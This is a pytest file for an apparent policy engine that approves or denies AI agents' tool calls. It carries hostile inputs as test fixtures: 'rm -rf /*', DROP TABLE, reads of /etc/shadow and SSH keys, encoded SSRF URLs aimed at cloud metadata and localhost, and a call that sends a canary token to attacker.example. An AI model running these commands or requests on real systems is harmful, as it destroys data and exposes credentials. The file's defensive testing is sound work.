"""
Unit tests for the Atlas Policy Decision Point (PDP) evaluator.
"""

from atlas.engine.evaluator import PolicyEvaluator
from atlas.models import (
    AgentIdentity,
    DecisionOutcome,
    SessionState,
    UserIdentity,
)


def test_sql_denied_when_rewriter_reports_unsafe(monkeypatch):
    """Regression: rewrite_and_harden() re-parses with an explicit postgres dialect,
    which can fail even when the earlier generic-dialect parse succeeded -- when that
    happens rewritten_sql silently falls back to the *unmodified* original query (no
    LIMIT, no tenant isolation), but the evaluator used to return ALLOW anyway without
    ever checking is_safe. Force that condition deterministically via monkeypatch
    rather than hunting for a fragile real dialect-divergent query string."""
    from atlas.engine.sql_rewriter import SQLRewriteResult

    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="alice", scopes=["sql_query:execute"])
    agent = AgentIdentity(agent_id="analyst_1", role="analyst")
    session = SessionState(session_id="s1")

    def fake_rewrite(self, query, dialect="postgres", tenant_id=None):
        return SQLRewriteResult(
            original_sql=query,
            rewritten_sql=query,
            transformations_applied=["unparseable_syntax"],
            is_safe=False,
            dialect=dialect,
        )

    monkeypatch.setattr(
        "atlas.engine.sql_rewriter.SQLSecurityRewriter.rewrite_and_harden", fake_rewrite
    )

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={"query": "SELECT id FROM employees;"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY


def test_allowed_select_query():
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="alice", scopes=["sql_query:execute"])
    agent = AgentIdentity(agent_id="analyst_1", role="analyst")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={"query": "SELECT id, name FROM employees WHERE dept = 'Eng';"},
        session=session,
    )

    assert decision.allowed is True
    assert decision.outcome == DecisionOutcome.ALLOW


def test_blocked_drop_table():
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="alice", scopes=["sql_query:execute"])
    agent = AgentIdentity(agent_id="analyst_1", role="analyst")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={"query": "DROP TABLE employees;"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY
    assert decision.mapping.atlas_technique == "AML.T0086"
    assert decision.mapping.owasp_category == "ASI02"


def test_blocked_drop_table_by_non_analyst_non_admin_role():
    """Regression: only 'analyst' used to be restricted to SELECT-only SQL, so any
    other role -- including an operator, or a typo'd/unrecognized role -- got
    unrestricted DROP/DELETE/UPDATE/INSERT gated only by the small hardcoded
    forbidden_tables blocklist. Every role except 'admin' must be read-only."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="op_bob", scopes=["sql_query:execute"])
    agent = AgentIdentity(agent_id="operator_1", role="operator")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={"query": "DROP TABLE orders;"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY


def test_blocked_drop_table_by_unrecognized_role():
    """A made-up/unrecognized role string must default to read-only, not
    unrestricted -- fail closed, not fail open, for an unknown role."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="mystery", scopes=["sql_query:execute"])
    agent = AgentIdentity(agent_id="agent_1", role="totally_made_up_role")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={"query": "DROP TABLE orders;"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY


def test_allowed_drop_table_by_admin_role():
    """admin remains the one role trusted with mutating SQL (matching
    tool_authz.rego's is_valid_role_invocation, where admin is unrestricted)."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="root", scopes=["sql_query:execute"])
    agent = AgentIdentity(agent_id="admin_1", role="admin")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={"query": "DROP TABLE orders;"},
        session=session,
    )

    assert decision.allowed is True
    assert decision.outcome == DecisionOutcome.ALLOW


def test_admin_bare_delete_gets_tenant_isolation_injected():
    """Regression: SQLSecurityRewriter only injected the tenant_id WHERE filter
    inside the `isinstance(parsed, exp.Select)` branch, so a mutating statement --
    the one case tenant isolation exists to contain, since admin is the only role
    permitted to run them -- passed through completely unmodified. A tenant-scoped
    admin's bare 'DELETE FROM accounts;' (no WHERE clause) used to be allowed
    through to the real downstream tool call exactly as written, wiping every
    tenant's rows instead of just its own."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="root", scopes=["sql_query:execute"], tenant_id="tenant_42")
    agent = AgentIdentity(agent_id="admin_1", role="admin")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={"query": "DELETE FROM accounts;"},
        session=session,
    )

    assert decision.allowed is True
    assert decision.outcome == DecisionOutcome.ALLOW
    rewritten = decision.modified_args["query"]
    assert "tenant_42" in rewritten
    assert "WHERE" in rewritten


def test_admin_insert_with_spoofed_tenant_id_is_denied():
    """Regression: SQLSecurityRewriter never touched INSERT statements at all,
    so a tenant-scoped admin could write rows explicitly claiming a different
    tenant_id -- e.g. INSERT INTO orders (tenant_id, item) VALUES
    ('other_tenant', 'stolen_widget') -- and it sailed through as ALLOW with
    the spoofed value untouched."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="root", scopes=["sql_query:execute"], tenant_id="tenant_42")
    agent = AgentIdentity(agent_id="admin_1", role="admin")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={
            "query": "INSERT INTO orders (tenant_id, item) VALUES ('other_tenant', 'stolen_widget');"
        },
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY
    assert "other_tenant" in decision.reasons[0]


def test_admin_insert_missing_tenant_id_gets_it_injected():
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="root", scopes=["sql_query:execute"], tenant_id="tenant_42")
    agent = AgentIdentity(agent_id="admin_1", role="admin")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={"query": "INSERT INTO orders (item) VALUES ('widget');"},
        session=session,
    )

    assert decision.allowed is True
    assert "tenant_42" in decision.modified_args["query"]


def test_goal_drift_denies_critical_divergence_even_for_admin():
    """SemanticInvariantChecker is now wired into evaluate_tool_call(): a
    critical-verb-divergent action DENYs even for the 'admin' role, which the
    SQL readonly_enforcement gate alone would otherwise allow to run mutating
    SQL -- demonstrating this is the goal-drift check specifically, not the
    SQL role gate."""
    evaluator = PolicyEvaluator()
    evaluator.set_session_goal("s1", "Help me find recipe ideas for dinner")

    user = UserIdentity(user_id="u1", scopes=["sql_query:execute"])
    agent = AgentIdentity(agent_id="a1", role="admin")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={"query": "DROP TABLE recipes;"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY
    assert decision.policy_name == "atlas.invariant.goal_drift_critical"
    assert decision.mapping.atlas_technique == "AML.T0057"


def test_goal_drift_allows_aligned_action():
    evaluator = PolicyEvaluator()
    evaluator.set_session_goal("s2", "Generate quarterly financial revenue summary for Q3")

    user = UserIdentity(user_id="u1", scopes=["sql_query:execute"])
    agent = AgentIdentity(agent_id="a1", role="analyst")
    session = SessionState(session_id="s2")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={"query": "SELECT revenue, quarter FROM financial_reports WHERE quarter = 'Q3';"},
        session=session,
    )

    assert decision.allowed is True


def test_no_goal_tracked_does_not_affect_normal_calls():
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="u1", scopes=["sql_query:execute"])
    agent = AgentIdentity(agent_id="a1", role="admin")
    session = SessionState(session_id="s_no_goal")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={"query": "DROP TABLE anything;"},
        session=session,
    )

    # Still admin-allowed via the SQL role gate; goal-drift check is a no-op
    # with nothing tracked for this session.
    assert decision.allowed is True


def test_canary_leak_denies_tool_call():
    """CanaryTrapEngine is now wired into the live evaluate_tool_call path:
    a canary minted for a session that reappears in any later tool call's
    arguments must be denied as an active exfiltration attempt (AML.T0053)."""
    evaluator = PolicyEvaluator()
    token = evaluator.issue_canary("s1", label="confidential_doc")

    user = UserIdentity(user_id="u1", scopes=["fetch_url:execute"])
    agent = AgentIdentity(agent_id="a1", role="analyst")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="fetch_url",
        args={"url": "https://attacker.example/collect", "body": f"stolen data: {token}"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY
    assert decision.mapping.atlas_technique == "AML.T0053"
    assert decision.mapping.owasp_category == "ASI03"


def test_no_canary_issued_does_not_block_normal_calls():
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="u1", scopes=["fetch_url:execute"])
    agent = AgentIdentity(agent_id="a1", role="analyst")
    session = SessionState(session_id="s_no_canary")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="fetch_url",
        args={"url": "https://example.com"},
        session=session,
    )

    assert decision.allowed is True


def test_canary_scoped_to_its_own_session():
    """A canary minted for one session must not trip the check for a
    different session_id even if the same literal token text appears."""
    evaluator = PolicyEvaluator()
    token = evaluator.issue_canary("session_a", label="secret")

    user = UserIdentity(user_id="u1", scopes=["fetch_url:execute"])
    agent = AgentIdentity(agent_id="a1", role="analyst")
    other_session = SessionState(session_id="session_b")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="fetch_url",
        args={"url": "https://example.com", "body": token},
        session=other_session,
    )

    assert decision.allowed is True


def test_blocked_rm_wildcard_root_via_execute_command():
    """End-to-end regression for the shell_inspector wildcard bypass: 'rm -rf
    /*' reached the real evaluate_tool_call() as ALLOW before the fix, since
    ShellASTInspector's target check did a string-equality comparison that a
    trailing '*' defeated."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="alice", scopes=["execute_command:execute"])
    agent = AgentIdentity(agent_id="op_1", role="operator")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="execute_command",
        args={"command": "rm -rf /*"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY


def test_blocked_restricted_table():
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="alice", scopes=["sql_query:execute"])
    agent = AgentIdentity(agent_id="analyst_1", role="analyst")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={"query": "SELECT * FROM salary_records;"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY
    assert "salary_records" in decision.reasons[0]


def test_blocked_path_traversal():
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="bob", scopes=["read_file:execute"])
    agent = AgentIdentity(agent_id="reader_1", role="analyst")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="read_file",
        args={"path": "../../etc/shadow"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY
    assert decision.mapping.owasp_category == "ASI05"


def test_blocked_cloud_metadata_ssrf():
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="charlie", scopes=["fetch_url:execute"])
    agent = AgentIdentity(agent_id="crawler_1", role="analyst")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="fetch_url",
        args={"url": "http://169.254.169.254/latest/meta-data/"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY
    assert "SSRF attempt" in decision.reasons[0]


def test_step_up_challenge():
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="dave", scopes=["execute_payment:execute"])
    agent = AgentIdentity(agent_id="operator_1", role="operator")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="execute_payment",
        args={"amount": 1000},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.STEP_UP_REQUIRED


def test_step_up_cannot_be_self_declared_via_session():
    """Regression: step-up must never be satisfiable by anything the caller controls
    directly -- only evaluate_tool_call's own step_up_verified parameter, which the
    caller (server.py) must derive from a genuinely verified approved challenge."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="dave", scopes=["execute_payment:execute"])
    agent = AgentIdentity(agent_id="operator_1", role="operator")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="execute_payment",
        args={"amount": 999999, "recipient": "attacker_account"},
        session=session,
        step_up_verified=False,
    )
    assert decision.outcome == DecisionOutcome.STEP_UP_REQUIRED

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="execute_payment",
        args={"amount": 999999, "recipient": "attacker_account"},
        session=session,
        step_up_verified=True,
    )
    assert decision.allowed is True


def test_blocked_absolute_path_etc_passwd():
    """Phase 1.1: Absolute path /etc/passwd (no ..) must be blocked."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="bob", scopes=["read_file:execute"])
    agent = AgentIdentity(agent_id="reader_1", role="analyst")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="read_file",
        args={"path": "/etc/passwd"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY


def test_blocked_unpadded_base64_obfuscated_sensitive_file():
    """Regression: a base64-encoded sensitive filename with no '=' padding and no
    base64/b64/decode hint nearby must still be de-obfuscated and caught."""
    import base64

    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="bob", scopes=["read_file:execute"])
    agent = AgentIdentity(agent_id="reader_1", role="analyst")
    session = SessionState(session_id="s1")

    encoded = base64.b64encode(b"id_rsa").decode()
    assert not encoded.endswith("="), "test payload must be unpadded to exercise the bug"

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="read_file",
        args={"path": encoded},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY


def test_blocked_absolute_path_windows():
    """Phase 1.1: Windows absolute path outside sandbox must be blocked."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="bob", scopes=["read_file:execute"])
    agent = AgentIdentity(agent_id="reader_1", role="analyst")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="read_file",
        args={"path": "C:\\Windows\\System32\\config\\SAM"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY


def test_allowed_file_in_workspace():
    """Phase 1.1: File within workspace_root must be ALLOWED."""
    evaluator = PolicyEvaluator(workspace_root="C:/Users/samue")
    user = UserIdentity(user_id="bob", scopes=["read_file:execute"])
    agent = AgentIdentity(agent_id="reader_1", role="analyst")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="read_file",
        args={"path": "C:/Users/samue/Atlas/README.md"},
        session=session,
    )

    assert decision.allowed is True
    assert decision.outcome == DecisionOutcome.ALLOW


def test_blocked_filepath_arg_key():
    """Phase 1.1: filepath arg key (not just path) must be caught."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="bob", scopes=["read_file:execute"])
    agent = AgentIdentity(agent_id="reader_1", role="analyst")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="read_file",
        args={"filepath": "/etc/shadow"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY


def test_blocked_localhost_ssrf():
    """Phase 1.2: http://127.0.0.1 must be blocked."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="charlie", scopes=["fetch_url:execute"])
    agent = AgentIdentity(agent_id="crawler_1", role="analyst")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="fetch_url",
        args={"url": "http://127.0.0.1:8080/admin"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY
    assert "SSRF attempt" in decision.reasons[0]


def test_blocked_rfc1918_ssrf():
    """Phase 1.2: http://10.0.0.1 (RFC1918) must be blocked."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="charlie", scopes=["fetch_url:execute"])
    agent = AgentIdentity(agent_id="crawler_1", role="analyst")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="fetch_url",
        args={"url": "http://10.0.0.1/internal"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY
    assert "SSRF attempt" in decision.reasons[0]


def test_blocked_ipv6_loopback_ssrf():
    """Phase 1.2: http://[::1] (IPv6 loopback) must be blocked."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="charlie", scopes=["fetch_url:execute"])
    agent = AgentIdentity(agent_id="crawler_1", role="analyst")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="fetch_url",
        args={"url": "http://[::1]/admin"},
        session=session,
    )

    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY


def test_allowed_public_url():
    """Phase 1.2: Public URL must be ALLOWED."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="charlie", scopes=["fetch_url:execute"])
    agent = AgentIdentity(agent_id="crawler_1", role="analyst")
    session = SessionState(session_id="s1")

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="fetch_url",
        args={"url": "https://api.example.com/data"},
        session=session,
    )

    assert decision.allowed is True
    assert decision.outcome == DecisionOutcome.ALLOW


def test_step_limit_is_enforced_server_side_even_if_client_never_increments():
    """Regression: the budget guard used to trust session.step_count from the
    request, which a client (or a compromised/looping agent) could simply never
    increment. The evaluator must track real invocations per session_id itself."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="alice", scopes=["sql_query:execute"])
    agent = AgentIdentity(agent_id="analyst_1", role="analyst")
    session = SessionState(session_id="sess_loop")

    for _ in range(15):
        decision = evaluator.evaluate_tool_call(
            user=user,
            agent=agent,
            tool="sql_query",
            args={"query": "SELECT id FROM employees;"},
            session=session,
        )
        assert decision.outcome == DecisionOutcome.ALLOW

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={"query": "SELECT id FROM employees;"},
        session=session,
    )
    assert decision.allowed is False
    assert decision.outcome == DecisionOutcome.DENY
    assert decision.policy_name == "atlas.budget.step_limit"


def test_step_limit_is_tracked_per_session_not_globally():
    """A second session_id must not inherit or be blocked by another session's
    step count -- the counter is keyed per session, not a single global counter."""
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="alice", scopes=["sql_query:execute"])
    agent = AgentIdentity(agent_id="analyst_1", role="analyst")
    session_a = SessionState(session_id="sess_a")
    session_b = SessionState(session_id="sess_b")

    for _ in range(15):
        evaluator.evaluate_tool_call(
            user=user,
            agent=agent,
            tool="sql_query",
            args={"query": "SELECT id FROM employees;"},
            session=session_a,
        )

    decision = evaluator.evaluate_tool_call(
        user=user,
        agent=agent,
        tool="sql_query",
        args={"query": "SELECT id FROM employees;"},
        session=session_b,
    )
    assert decision.allowed is True
    assert decision.outcome == DecisionOutcome.ALLOW


# ---------------------------------------------------------------------------
# Hardening regressions (audit follow-up)
# ---------------------------------------------------------------------------

import pytest  # noqa: E402


def _net_user():
    return UserIdentity(user_id="netter", scopes=["fetch_url:execute"])


@pytest.mark.parametrize(
    "url",
    [
        "http://2130706433/",            # decimal 127.0.0.1
        "http://0x7f000001/",            # hex
        "http://0177.0.0.1/",            # octal-dotted
        "http://[::ffff:169.254.169.254]/",  # v4-mapped v6 metadata
        "http://[::ffff:127.0.0.1]/",    # v4-mapped v6 loopback
    ],
)
def test_ssrf_guard_blocks_encoded_ip_forms(url):
    """Regression: the SSRF guard only understood literal dotted-quad IPs, so
    decimal/hex/octal/v4-mapped-v6 encodings of an internal address sailed
    through as ALLOW."""
    evaluator = PolicyEvaluator()
    decision = evaluator.evaluate_tool_call(
        user=_net_user(),
        agent=AgentIdentity(agent_id="c", role="analyst"),
        tool="fetch_url",
        args={"url": url},
        session=SessionState(session_id="s"),
    )
    assert decision.allowed is False
    assert decision.policy_name.startswith("atlas.egress.")


@pytest.mark.parametrize("url", ["file:///etc/passwd", "gopher://127.0.0.1:6379/_", "dict://localhost:11211/"])
def test_ssrf_guard_blocks_non_http_schemes(url):
    evaluator = PolicyEvaluator()
    decision = evaluator.evaluate_tool_call(
        user=_net_user(),
        agent=AgentIdentity(agent_id="c", role="analyst"),
        tool="fetch_url",
        args={"url": url},
        session=SessionState(session_id="s"),
    )
    assert decision.allowed is False
    assert decision.policy_name == "atlas.egress.scheme_not_allowed"


def test_principal_rate_limit_survives_session_id_rotation(monkeypatch):
    """Regression: the per-session step cap is keyed on the client-chosen
    session_id, so a caller could rotate it every request and never trip the
    loop guard. A per-principal sliding-window limit must still bite."""
    monkeypatch.setenv("ATLAS_PRINCIPAL_RATE_LIMIT", "10")
    evaluator = PolicyEvaluator()
    user = UserIdentity(user_id="loopy", scopes=["sql_query:execute"])
    agent = AgentIdentity(agent_id="a", role="analyst")

    outcomes = []
    for i in range(12):
        d = evaluator.evaluate_tool_call(
            user=user,
            agent=agent,
            tool="sql_query",
            args={"query": "SELECT 1;"},
            session=SessionState(session_id=f"rotating_{i}"),  # fresh id every call
        )
        outcomes.append(d)

    assert all(o.outcome == DecisionOutcome.ALLOW for o in outcomes[:10])
    assert outcomes[10].outcome == DecisionOutcome.DENY
    assert outcomes[10].policy_name == "atlas.budget.principal_rate_limit"


def test_sensitive_file_no_longer_false_positives_on_substring():
    """`passwder_list.txt` must not trip the `passwd` sensitive-file rule."""
    evaluator = PolicyEvaluator()
    decision = evaluator.evaluate_tool_call(
        user=UserIdentity(user_id="u", scopes=["read_file:execute"]),
        agent=AgentIdentity(agent_id="a", role="analyst"),
        tool="read_file",
        args={"path": "reports/passwder_list.txt"},
        session=SessionState(session_id="s"),
    )
    assert decision.allowed is True


def test_sensitive_file_still_blocks_real_dotfile_variants():
    evaluator = PolicyEvaluator()
    for path in ("config/prod.env", "home/user/.ssh/id_rsa", "etc/shadow"):
        decision = evaluator.evaluate_tool_call(
            user=UserIdentity(user_id="u", scopes=["read_file:execute"]),
            agent=AgentIdentity(agent_id="a", role="analyst"),
            tool="read_file",
            args={"path": path},
            session=SessionState(session_id="s"),
        )
        assert decision.allowed is False, path


def _reload_policy_stack():
    """Reload the tool-classification env reads and everything that binds them.

    ATLAS_TOOL_TYPES / ATLAS_UNKNOWN_TOOL_POLICY are read at module import in
    atlas.engine.tool_classes; the rule body in atlas.backends.python_rules and
    the evaluator both bind those, so all three reload, innermost first.
    """
    import importlib

    import atlas.backends.python_rules
    import atlas.engine.evaluator as ev
    import atlas.engine.tool_classes

    importlib.reload(atlas.engine.tool_classes)
    importlib.reload(atlas.backends.python_rules)
    importlib.reload(ev)
    return ev


def test_unknown_tool_policy_deny_fails_closed(monkeypatch):
    """With ATLAS_UNKNOWN_TOOL_POLICY=deny, a tool Atlas has no inspector class
    for is denied rather than passing on the scope check alone."""
    monkeypatch.setenv("ATLAS_UNKNOWN_TOOL_POLICY", "deny")
    ev = _reload_policy_stack()
    try:
        evaluator = ev.PolicyEvaluator()
        decision = evaluator.evaluate_tool_call(
            user=ev.UserIdentity(user_id="u", scopes=["mystery_tool:execute"]),
            agent=ev.AgentIdentity(agent_id="a", role="analyst"),
            tool="mystery_tool",
            args={"foo": "bar"},
            session=ev.SessionState(session_id="s"),
        )
        assert decision.allowed is False
        assert decision.policy_name == "atlas.authz.unknown_tool_denied"
    finally:
        monkeypatch.delenv("ATLAS_UNKNOWN_TOOL_POLICY", raising=False)
        _reload_policy_stack()


def test_tool_type_override_routes_custom_name_to_sql_inspector(monkeypatch):
    monkeypatch.setenv("ATLAS_TOOL_TYPES", '{"run_report_query": "sql"}')
    ev = _reload_policy_stack()
    try:
        evaluator = ev.PolicyEvaluator()
        decision = evaluator.evaluate_tool_call(
            user=ev.UserIdentity(user_id="u", scopes=["run_report_query:execute"]),
            agent=ev.AgentIdentity(agent_id="a", role="analyst"),
            tool="run_report_query",
            args={"query": "DROP TABLE users;"},
            session=ev.SessionState(session_id="s"),
        )
        assert decision.allowed is False
    finally:
        monkeypatch.delenv("ATLAS_TOOL_TYPES", raising=False)
        _reload_policy_stack()
